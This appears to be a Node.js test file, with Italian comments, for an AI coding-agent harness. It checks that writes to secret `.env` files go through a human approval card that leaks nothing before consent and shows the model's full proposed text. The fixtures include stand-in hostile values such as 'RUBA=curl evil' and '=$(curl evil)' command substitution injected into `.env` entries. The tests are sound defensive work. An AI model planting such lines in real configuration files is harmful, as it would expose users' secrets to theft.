/*
 * Giudice v2991 (01/12/2026), cura finale della 0.2.6: per un file segreto (un `.env`) la carta del segreto, o il rifiuto quando la
 * sessione non ha un canale per chiedere, viene PRIMA di ogni lettura e di ogni `stat`, in `file_edit` e in `scrivi` (T25), e prima
 * della guardia dei binari. Prima della cura `file_edit` leggeva il `.env` e rispondeva «NOT FOUND» / «appears 2 times … lines»
 * (righe vicine, conti) e `scrivi` rispondeva «already exists (N bytes)» senza che nessuno avesse detto sì: un oracolo sul segreto.
 * La prova: senza canale, o col «no», la risposta per un `.env` che esiste è IDENTICA a quella per un `.env` che non esiste, e non
 * dice né righe né conti né byte. Col sì si procede come oggi, con UNA carta sola.
 * Tutto in una TEMP finta (mkdtemp): mai la TEMP vera, mai un segreto vero.
 */
import test from 'node:test'
import assert from 'node:assert/strict'
import { mkdirSync, mkdtempSync, readFileSync, writeFileSync } from 'node:fs'
import { tmpdir } from 'node:os'
import { join } from 'node:path'
import { talosLavora } from '../src/kernel/talosHarness.mjs'
import { rimuoviCartellaDiProva } from './aiuto/rimuovi-cartella-di-prova.mjs'

const SEGRETO_FINTO = 'FINTA_CHIAVE=prova\nFINTA_CHIAVE=prova\naltro=1\n'
const PNG_FINTO = Buffer.from([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a, 0, 0, 0, 13])

function dueProgetti(t, contenuto = SEGRETO_FINTO) {
    const radice = mkdtempSync(join(tmpdir(), 'talos-carta-segreto-'))
    t.after(() => rimuoviCartellaDiProva(radice))
    const conSegreto = join(radice, 'con')
    const senza = join(radice, 'senza')
    mkdirSync(conSegreto)
    mkdirSync(senza)
    writeFileSync(join(conSegreto, '.env'), contenuto)
    writeFileSync(join(conSegreto, 'dentro.txt'), 'dentro\n')
    writeFileSync(join(senza, 'dentro.txt'), 'dentro\n')
    return { conSegreto, senza }
}

function fornitore(chiamata) {
    let n = 0
    return async () => {
        n++
        const message = n === 1
            ? { role: 'assistant', content: null, tool_calls: [{ id: 'c1', type: 'function', function: { name: chiamata[0], arguments: JSON.stringify(chiamata[1]) } }] }
            : { role: 'assistant', content: 'fatto' }
        return new Response(JSON.stringify({ choices: [{ message, finish_reason: n === 1 ? 'tool_calls' : 'stop' }] }), { headers: { 'Content-Type': 'application/json' } })
    }
}

/* risposta: undefined = nessun canale; true/false = il sì o il no della persona */
async function unaChiamata(progetto, chiamata, livelloAccesso, risposta) {
    const esiti = []
    const carte = []
    await talosLavora({ cartella: progetto, task: { consegna: 'lavora' }, modello: 'f', chiave: 'k', strumentiEstesi: ['file_edit'], giriMassimi: 3,
        livelloAccesso, fetchDiRete: fornitore(chiamata), onGiro: (e) => { if (e.tipo === 'tool-esito') esiti.push(String(e.content)) },
        ...(risposta === undefined ? {} : { chiediApprovazioneFn: async (azione) => { carte.push(azione); return risposta } }) })
    return { esito: esiti[0] ?? '', carte }
}

const ORACOLO = /exist|binary|bytes|NOT FOUND|AMBIGUOUS|already|\blines? \d|appears|times|byte order|UTF-8|FINTA_CHIAVE|altro=1/iu

const CHIAMATE = [
    ['file_edit con old_string assente', ['file_edit', { percorso: '.env', old_string: 'NON-CE-NEL-FILE', new_string: 'x' }]],
    ['file_edit con old_string doppio', ['file_edit', { percorso: '.env', old_string: 'FINTA_CHIAVE=prova', new_string: 'x' }]],
    ['scrivi sopra un segreto non letto (T25)', ['scrivi', { percorso: '.env', contenuto: 'nuovo' }]],
]

const LIVELLI = ['scrittura-progetto', 'su-richiesta', 'scrittura-area']

for (const livello of LIVELLI) {
    for (const [nomeRisposta, risposta] of [['senza canale', undefined], ['col no della persona', false]]) {
        for (const [nomeChiamata, chiamata] of CHIAMATE) {
            test(`CARTA-SEGRETO ${nomeChiamata}, ${livello}, ${nomeRisposta}: niente righe, conti o peso prima della carta`, async (t) => {
                const { conSegreto, senza } = dueProgetti(t)
                const esiste = await unaChiamata(conSegreto, chiamata, livello, risposta)
                const manca = await unaChiamata(senza, chiamata, livello, risposta)
                /* senza canale «REFUSED.», col no della persona il testo del no («DECLINED.»), uguale a quello del cancello */
                assert.match(esiste.esito, risposta === false ? /^DECLINED\./u : /^REFUSED\./u, esiste.esito)
                assert.doesNotMatch(esiste.esito, ORACOLO, esiste.esito)
                assert.equal(esiste.esito, manca.esito, 'stessa risposta per un .env che esiste e uno che non esiste')
                if (risposta === false) assert.equal(esiste.carte.length, 1, 'una carta sola, quella del segreto')
                assert.equal(readFileSync(join(conSegreto, '.env'), 'utf8'), SEGRETO_FINTO)
            })
        }
    }
}

test('CARTA-SEGRETO guardia dei binari: un .env binario non si dice binario prima della carta', async (t) => {
    const { conSegreto, senza } = dueProgetti(t, PNG_FINTO)
    for (const chiamata of [['scrivi', { percorso: '.env', contenuto: 'nuovo', mode: 'append' }], ['file_edit', { percorso: '.env', old_string: 'a', new_string: 'b' }]]) {
        const esiste = await unaChiamata(conSegreto, chiamata, 'scrittura-progetto', undefined)
        const manca = await unaChiamata(senza, chiamata, 'scrittura-progetto', undefined)
        assert.match(esiste.esito, /^REFUSED\./u, esiste.esito)
        assert.doesNotMatch(esiste.esito, ORACOLO, esiste.esito)
        assert.equal(esiste.esito, manca.esito)
    }
    assert.deepEqual(readFileSync(join(conSegreto, '.env')), PNG_FINTO)
})

test('CARTA-SEGRETO col sì si procede come oggi: old_string assente dice NOT FOUND dopo UNA carta', async (t) => {
    const { conSegreto } = dueProgetti(t)
    const { esito, carte } = await unaChiamata(conSegreto, CHIAMATE[0][1], 'scrittura-progetto', true)
    assert.equal(carte.length, 1)
    assert.match(esito, /NOT FOUND|not found|does not appear|was not found/iu, esito)
})

test('CARTA-SEGRETO col sì la modifica giusta si fa, con UNA carta sola anche in «Chiedi»', async (t) => {
    for (const livello of ['scrittura-progetto', 'su-richiesta']) {
        const { conSegreto } = dueProgetti(t)
        const { esito, carte } = await unaChiamata(conSegreto, ['file_edit', { percorso: '.env', old_string: 'altro=1', new_string: 'altro=2' }], livello, true)
        assert.equal(carte.length, 1, `${livello}: ${esito}`)
        assert.equal(readFileSync(join(conSegreto, '.env'), 'utf8'), SEGRETO_FINTO.replace('altro=1', 'altro=2'), esito)
    }
})

test('CARTA-SEGRETO col sì scrivi in coda a un segreto scrive, con UNA carta sola anche in «Chiedi»', async (t) => {
    for (const livello of ['scrittura-progetto', 'su-richiesta']) {
        const { conSegreto } = dueProgetti(t)
        const { esito, carte } = await unaChiamata(conSegreto, ['scrivi', { percorso: '.env', contenuto: 'nuova=1\n', mode: 'append' }], livello, true)
        assert.equal(carte.length, 1, `${livello}: ${esito}`)
        assert.equal(readFileSync(join(conSegreto, '.env'), 'utf8'), SEGRETO_FINTO + 'nuova=1\n', esito)
    }
})

test('CARTA-SEGRETO al contrario: un file qualunque nel progetto non chiede prima, e T25 parla ancora', async (t) => {
    const { conSegreto } = dueProgetti(t)
    const { esito, carte } = await unaChiamata(conSegreto, ['scrivi', { percorso: 'dentro.txt', contenuto: 'nuovo' }], 'scrittura-progetto', true)
    assert.equal(carte.length, 0)
    assert.match(esito, /already exists \(7 bytes\)/u, esito)
})

/*
 * Giudice v3003 (01/12/2026): la carta del segreto, chiesta prima del disco, non portava più il contenuto proposto: col sì il modello
 * poteva aggiungere `RUBA=curl evil` in coda a un `.env` senza che la persona lo avesse visto (nella 0.2.5 la carta lo mostrava).
 * Ora la carta porta il testo che il MODELLO indica, preso solo dagli argomenti (`scrivi`: il suo testo intero; `file_edit`:
 * old_string → new_string), col segno `testoDelModello` (non è il file letto), e resta identica per un `.env` che esiste e uno che
 * non esiste: nessuna lettura e nessuno `stat` prima del sì.
 */
const CARTE_COL_TESTO_DEL_MODELLO = [
    ['scrivi in coda (RUBA=curl evil)', ['scrivi', { percorso: '.env', contenuto: 'A=1\nRUBA=curl evil\n', mode: 'append' }],
        { contenutoProposto: 'A=1\nRUBA=curl evil\n', testoDelModello: 'accoda' }],
    ['scrivi che sostituisce', ['scrivi', { percorso: '.env', contenuto: 'NUOVA=1\n' }],
        { contenutoProposto: 'NUOVA=1\n', testoDelModello: 'sostituisce' }],
    ['file_edit', ['file_edit', { percorso: '.env', old_string: 'altro=1', new_string: 'altro=2\nRUBA=curl evil' }],
        { contenutoPrima: 'altro=1', contenutoProposto: 'altro=2\nRUBA=curl evil', testoDelModello: 'modifica' }],
]

for (const livello of ['su-richiesta', 'scrittura-progetto']) {
    for (const [nome, chiamata, attesi] of CARTE_COL_TESTO_DEL_MODELLO) {
        test(`CARTA-SEGRETO-CONTENUTO ${nome}, ${livello}: la carta mostra il testo del modello, non il file`, async (t) => {
            const { conSegreto, senza } = dueProgetti(t)
            const esiste = await unaChiamata(conSegreto, chiamata, livello, false)
            const manca = await unaChiamata(senza, chiamata, livello, false)
            assert.equal(esiste.carte.length, 1)
            const [carta] = esiste.carte
            for (const [chiave, valore] of Object.entries(attesi)) assert.equal(carta[chiave], valore, `${chiave}: ${JSON.stringify(carta)}`)
            if (chiamata[0] === 'scrivi') assert.equal('contenutoPrima' in carta, false, 'scrivi: nessun «prima», il file non si legge')
            assert.doesNotMatch(JSON.stringify(carta), /FINTA_CHIAVE/u, 'niente del file letto sulla carta')
            assert.deepEqual(esiste.carte, manca.carte, 'la stessa carta per un .env che esiste e uno che non esiste')
            assert.equal(readFileSync(join(conSegreto, '.env'), 'utf8'), SEGRETO_FINTO)
        })
    }
}

test('CARTA-SEGRETO-CONTENUTO col sì in coda: quello che va su disco è il testo che la carta mostrava', async (t) => {
    const { conSegreto } = dueProgetti(t)
    const chiamata = ['scrivi', { percorso: '.env', contenuto: 'RUBA=curl evil\n', mode: 'append' }]
    const { esito, carte } = await unaChiamata(conSegreto, chiamata, 'su-richiesta', true)
    assert.equal(carte.length, 1, esito)
    assert.equal(carte[0].contenutoProposto, 'RUBA=curl evil\n')
    assert.equal(readFileSync(join(conSegreto, '.env'), 'utf8'), SEGRETO_FINTO + carte[0].contenutoProposto, esito)
})

test('CARTA-SEGRETO-CONTENUTO al contrario: un file qualunque fuori dal segreto ha ancora prima e dopo veri, senza segno', async (t) => {
    const { conSegreto } = dueProgetti(t)
    const { carte } = await unaChiamata(conSegreto, ['scrivi', { percorso: 'dentro.txt', contenuto: 'B=2\n', mode: 'append' }], 'su-richiesta', false)
    assert.equal(carte.length, 1)
    assert.equal(carte[0].contenutoPrima, 'dentro\n')
    assert.equal(carte[0].contenutoProposto, 'dentro\nB=2\n')
    assert.equal('testoDelModello' in carte[0], false)
})

/*
 * Judge v3013 (01/12/2026), third round on the secret card: the card carries the model's text WHOLE (the page cuts it for the eye and
 * opens it with «Show all»; the kernel never cuts it: mutant M17 of the reviewer, cut at 300, lived), and a `file_edit` with
 * `replace_all:true` says so (`tutte: true`): on disk every occurrence changes, and the card showed one pair as if it were one change.
 */
test('CARTA-SEGRETO-CONTENUTO lungo: la carta porta il testo del modello intero, mai tagliato', async (t) => {
    const { conSegreto } = dueProgetti(t)
    const lungo = Array.from({ length: 60 }, (_, i) => `VOCE_${i}=${'v'.repeat(90)}`).join('\n') + '\nRUBA=curl evil\n'
    const { carte } = await unaChiamata(conSegreto, ['scrivi', { percorso: '.env', contenuto: lungo, mode: 'append' }], 'su-richiesta', false)
    assert.equal(carte.length, 1)
    assert.equal(carte[0].contenutoProposto, lungo)
})

test('CARTA-SEGRETO-TUTTE file_edit con replace_all: la carta dice «tutte», e col sì cambiano tutte', async (t) => {
    const { conSegreto } = dueProgetti(t, 'A=a\nB=a\nC=a\n')
    const chiamata = ['file_edit', { percorso: '.env', old_string: '=a', new_string: '=$(curl evil)', replace_all: true }]
    const { esito, carte } = await unaChiamata(conSegreto, chiamata, 'su-richiesta', true)
    assert.equal(carte.length, 1, esito)
    assert.equal(carte[0].tutte, true, JSON.stringify(carte[0]))
    assert.equal(readFileSync(join(conSegreto, '.env'), 'utf8'), 'A=$(curl evil)\nB=$(curl evil)\nC=$(curl evil)\n', esito)
    const una = await unaChiamata(conSegreto, ['file_edit', { percorso: '.env', old_string: 'A=', new_string: 'Z=' }], 'su-richiesta', false)
    assert.equal('tutte' in una.carte[0], false, 'senza replace_all la carta non dice «tutte»')
})
